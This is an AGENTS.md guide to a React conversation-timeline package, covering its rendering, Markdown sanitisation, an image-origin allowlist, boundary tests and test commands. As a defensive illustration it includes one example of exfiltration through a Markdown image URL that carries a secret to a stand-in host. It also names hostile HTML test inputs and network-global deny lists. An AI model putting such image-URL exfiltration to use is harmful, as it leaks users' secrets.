# AGENTS.md

This file guides coding agents working in `packages/conversation-ui`
(`@consola/conversation-ui`). `CLAUDE.md` imports it with `@AGENTS.md`, so
Claude Code reads it too. The repository's guide is the root `AGENTS.md`.
Paths below are relative to `packages/conversation-ui`.

## What it is

A conversation's view, in Consola's look: the timeline (42.28, Linear
CON-196 of project 42, "The t3 fork"). It draws every item of a thread from
the projection `@consola/conversation-client` keeps, live or folded from a
stored record, and opens no connection of its own. The composer joins it in
42.29 (CON-197), Consola's own item kinds in 42.30 (CON-198), and an MCP app's
frame in 42.42 (CON-210). It replaces `@consola/agent-ui` (42.55, CON-223):
cloud-web mounts it in 42.31 and 42.32 (CON-199, CON-200), the desktop's
renderer in 42.39 (CON-207).

t3 has no view package to fork (its web app has `ChatView`, its mobile app
`ThreadFeed`), so this is Consola's own code, AGPL (`package.json`; the root
`LICENSE`), checked by Biome and Oxlint like the rest of Consola's code. It
ports no file of t3's.

## Mounting it

```tsx
import { ConversationTimeline } from '@consola/conversation-ui';
import '@consola/conversation-ui/styles.css';

<Theme>{/* Radix Themes, the app's own */}
  <div style={{ height: '100%' }}>
    <ConversationTimeline
      projection={state.stream.projection}  // ConversationThreadState, from followThread
      status={state.status}
      error={state.error}
      imageOrigins={['https://assets.sprocket.test']}  // default: none
    />
  </div>
</Theme>;
```

- The app follows the thread (`conversation-client`'s `followThread`, or
  `applyThreadStreamItem` over a stored record) and hands the view each state.
  The view never touches a socket: cloud-web's `ui` mounts it, and that layer
  may not.
- It fills its parent's height and scrolls inside it, so the parent has a
  definite height. It reads Radix Themes' tokens from the page's `<Theme>`, so
  it takes the app's accent, radius and appearance, light or dark, with no
  setting of its own.
- The package ships source (`exports` point at `src/`): the app's bundler
  builds it, as it builds `conversation-client`. React, React DOM and Radix
  Themes are peers.
- `ConversationViewContext` carries the image policy and the attachment
  preview to every row; `Markdown` and `TurnItemView` read it, so a view
  drawing them alone (a story, a test) provides it or gets the defaults.

## What it draws

`timeline/rows.ts` (`timelineRows`) turns the projection into rows: the host's
`visibleTurnItems`, in the order it committed them, one row per item, keyed
by the item's source thread and id. Left out, as t3 leaves them out: items of a
rolled-back run and a superseded stop's result (the wire's
`createOrchestrationV2TurnItemVisibility`), and a message still waiting in the
queue, which the composer shows until its turn starts. Checkpoints are drawn.

`items/TurnItemView.tsx`'s `ITEM_VIEWS` has a view for each of the wire's 26
kinds, typed so a kind the wire gains fails the typecheck until it has one.
The views are grouped by what they are: `messages.tsx` (messages, thinking, a
proposed plan, a to-do list, a notification), `tools.tsx` (commands, file
changes, searches, a tool, a subagent, a checkpoint), `requests.tsx`
(approvals, questions, secrets, links, reports: what was asked and how it
ended; answering is the composer's) and `notices.tsx` (a stop, a notice, an
error, a compaction, a handoff, a fork, a thread started). Each uses
`conversation-client`'s presentation helpers where one exists (a command's
display text, a tool call's lines, an item's output text, a compaction's
label, a question's answer).

- **An unknown kind** (a newer host's, or one of Consola's own before its
  view lands) draws as a plain row naming its kind and title
  (`UnknownItemView`), never as nothing.
- **An MCP app** (a `dynamic_tool` item whose output names one,
  `harness-core`'s `mcpAppFromToolItem`) draws as a placeholder row naming its
  server and tool, with no frame, until 42.42 draws the app.
- `testing/items.ts` holds one fixture of each kind (`ITEM_FIXTURES`, held to
  every kind by `satisfies`), which the tests and the dev page draw.

## Every item is untrusted

An agent's text, a tool's output and a file's content can carry anything.

- **Text** an agent or a person wrote (messages, thinking, a plan, a
  subagent's task and answer, summaries, a question) is Markdown
  (`markdown/Markdown.tsx`): `react-markdown` with GitHub-flavoured Markdown
  (`remark-gfm`), raw HTML parsed (`rehype-raw`) and then cleaned with
  GitHub's allowlist (`rehype-sanitize`, whose `defaultSchema` is
  `hast-util-sanitize`'s), as t3 cleans a chat's (`shared/src/markdownHast.ts`,
  decided 2026-11-28). The schema (`markdown/sanitizeSchema.ts`) is t3's less
  t3's own link schemes and image protocols, with `title` dropped everywhere
  (an agent's hover text could pose as Consola's) and `<style>` stripped with
  its text. What survives is what agents write that Markdown cannot:
  `<details>`, `<br>`, `<kbd>`, `<sub>`/`<sup>`, `<picture>`, tables; scripts,
  styles, frames, forms, embeds and every event handler go, and an `<input>`
  stays only as a task list's disabled checkbox.
- **Program text** (a command and its output, a diff, a tool's input and
  output, search results) is drawn as text in a `<pre>`, which React escapes,
  cut at `MAX_TEXT_CHARS` with the rest counted.
- **The tree becomes React elements**, never an HTML string: no
  `dangerouslySetInnerHTML`, `innerHTML` or `srcdoc` anywhere (the boundary
  test refuses them).
- **Links say where they go.** Every link that leaves the page opens apart
  from it (`target="_blank" rel="noopener noreferrer"`, which the boundary test
  checks on every element with a `target`), carries its address as its title,
  and names its host after its text when the text does not already show it. A
  footnote's link stays on the page.

## Images load only from allowed origins

Drawing an answer fetches every image URL in it, and a URL can carry data out
(`![](https://example.test/?q=<a secret>)`), from Markdown as much as from raw
`<img>`, a `<picture>`'s `<source>` or a `srcset`. The decision
(`markdown/imagePolicy.ts`), the owner's to override:

- **No proxy.** The app passes the origins images may load from
  (`imageOrigins`; `makeImagePolicy` keeps each http or https origin and drops
  anything else). By default there are none.
- An image loads only when its address is absolute, http or https, has no
  credentials in it, and is on an allowed origin. A relative address would
  load from the app's own origin, which nobody allowed, so it is refused too.
- Every other image is never fetched: it is drawn as a link to it saying the
  image was not loaded, with its alt text and its host (plain text when the
  address is not a web address).
- A `<source>` loads only when every image of its `srcset` is allowed (the
  allowlist keeps `srcset` with any URL), and every `<source>` of a picture
  whose `<img>` was refused goes. An allowed image loads lazily and without a
  referrer.
- An attachment's preview (`attachmentPreviewUrl`, which the app answers) is
  drawn only from a `blob:` URL or a raster `data:` image, which the app made
  and which reach no network. An agent's `data:` image in Markdown is refused
  like any other.

It is enforced in the renderer, twice: a rehype pass after the allowlist
(`markdown/rehypeImagePolicy.ts`) rewrites the tree, and the components that
draw `<img>` and `<source>` check again. A content security policy on the
app's page (`img-src`) is welcome as a third wall, but the view does not rely
on one.

## The look

`src/styles.css`, every rule scoped to `.consola-conversation` (the root the
timeline draws), with Radix Themes' tokens only (`--gray-*`, `--accent-*`,
`--space-*`, `--radius-*`, `--font-size-*`, `--code-font-family`), so it
follows the page's theme. Status chips are Radix `Badge`s.

- Inside `.radix-themes`, a theme of radius "none" makes `var(--radius-full)`
  0px, so a pill gives its radius literally (`9999px`).
- Radix's `--accent-contrast` is text on an accent fill; links use
  `--accent-11`.
- The elements the allowlist lets through have styles here (`details`, `kbd`,
  `sub`/`sup`, `picture`, tables, task lists): `agent-ui`'s guide assumed t3
  drew no raw HTML, so it styles none of them.
- One `@keyframes` (`cui-pulse`, a streaming answer's dot) is page-global, as
  every keyframe is; it is prefixed so no page's own collides.

## The list

`timeline/ConversationTimeline.tsx` draws only the rows near the view
(`@tanstack/react-virtual`, each row measured as it draws, `OVERSCAN_ROWS`
beyond each edge), so a long conversation scrolls without drawing every row.

- It opens at the end, and follows the end while the person is there
  (`FOLLOW_SLACK_PX`): a new item, or an answer that grows as it streams,
  keeps the last line in view. Scrolled up, it stays where the person is and
  offers "Jump to the latest", which never takes the keyboard by itself.
- It says where the thread stands: loading, reconnecting, or what the host
  said when it refused the thread; and "Nothing has been said yet." for an
  empty one.
- The virtualizer's functions change with every measure, so the React
  Compiler would skip the component (`react/incompatible-library`, disabled
  there with that reason).

## The rule

`src/boundary.test.ts` enforces it from the syntax tree:

- among packages, a source file imports only `@consola/conversation` (any
  entry), `@consola/conversation-client`'s entries but those that reach a host
  (`REFUSED_CLIENT_ENTRIES`: `connection`, `authorization`, `rpc`),
  `@consola/harness-core`'s contract side (root, `client`, `modelShortName`,
  `shared/…`), each harness's `client` and `settings`, and the view libraries
  (`VIEW_LIBRARIES`: React, Radix Themes, the Markdown pipeline, the
  virtualizer, `hast`'s types). So no `orchestration`, host, runner,
  `harness-*` server or test code, nothing from `vendor/t3code` or
  `@consola/agent-ui`, no `node:` builtin, no SDK, no `effect` module (the
  composer adds the ones it reads, each read first);
- it names no global that reaches the network, storage or another page
  (`MACHINE_GLOBALS`: `fetch`, `WebSocket`, `Image`, `navigator`, `window`,
  `document`, storage, `postMessage`…; a local named like one reads as it, so
  name it otherwise), never sets HTML from a string (`HTML_SINKS`), and gives
  every element with a `target` `rel="noopener noreferrer"`;
- what each entry point reaches holds no test code (`*.test.*`, `testing/`);
- `package.json` is AGPL and depends on the wire, the client, harness-core and
  the view libraries alone, with React, React DOM and Radix Themes as peers.

**The bundle.** `build/browserGuard.ts` checks what the boundary test cannot
see, every module a browser bundle of the view reaches, other packages'
included, as `agent-ui`'s `serverSdkGuard` does for its own:
`build/browserGuard.test.ts` builds `src/index.ts` as an embedder's bundler
would (React, React DOM and Radix Themes left to the page) through the guard,
and checks the output names no closed-source SDK; fixtures show the guard
fails a build on a Node builtin, a harness's Node side (by its name or by its
path), `harness-testing`, `conversation-client`'s connection or the host,
naming the importing file.

## Tests

```bash
pnpm --filter @consola/conversation-ui test        # unit (Node) and browser (Chromium)
pnpm --filter @consola/conversation-ui typecheck   # effect-tsgo, the browser's program and Node's
pnpm --filter @consola/conversation-ui exec playwright install chromium   # once
pnpm --filter @consola/conversation-ui dev         # the dev page, http://localhost:5177
```

- **Unit** (`*.test.ts`, Node): the boundary, the bundle guard, the image
  policy (origins, `srcset` read as HTML reads one, attachment previews) and
  the rows.
- **Browser** (`*.browser.test.tsx`, Vitest's browser mode with Playwright's
  Chromium, inside Radix Themes, `testing/render.tsx`): every kind's fixture
  draws, an unknown kind is a plain row, an app is a placeholder; hostile HTML
  (a `<script>`, an `onerror`, a `style`, an `<iframe>`, a form, a
  `javascript:` link, an embed) draws harmless and the allowlist's elements
  draw; links open apart and name their host; an image on another origin is
  never requested (Playwright's record of every request the page makes,
  `watchRequests`), from Markdown, raw `<img>`, `<picture>` or a `srcset`,
  while allowed ones load from a loopback image server the config starts
  (`imageServerPort`); 2,000 rows draw a few dozen, and the list follows the
  end; both appearances read; and a replayed fixture's conversation is drawn
  from a host.
- **The host.** The browser project's global setup (`testing/hostSession.ts`)
  starts `@consola/host`'s replay session (`consola-host session --dev`, t3's
  recorded Claude `simple` fixture) on a machine of its own, as the host's
  tests do, and sends the fixture's message (`testing/sendFixtureMessage.ts`);
  `host.browser.test.tsx` follows the thread from the page with
  `conversation-client` over the page's own `WebSocket` and `fetch`, as an
  app's services would, and the timeline draws the message and the answer.
  The typecheck and the setup read the host's test modules, and through them
  `@consola/runner-protocol`'s build, which Turborepo builds first.
- The browser project prebundles every dependency the page loads in one pass
  (`optimizeDeps.include`): one found later is optimised on its own, with a
  React of its own, and its hooks fail.

CI checks the package in the per-package matrix
(`.github/scripts/ci-scope.mjs`), which installs Chromium first through the
package's `setup:browser` script, and `pnpm test` runs it.
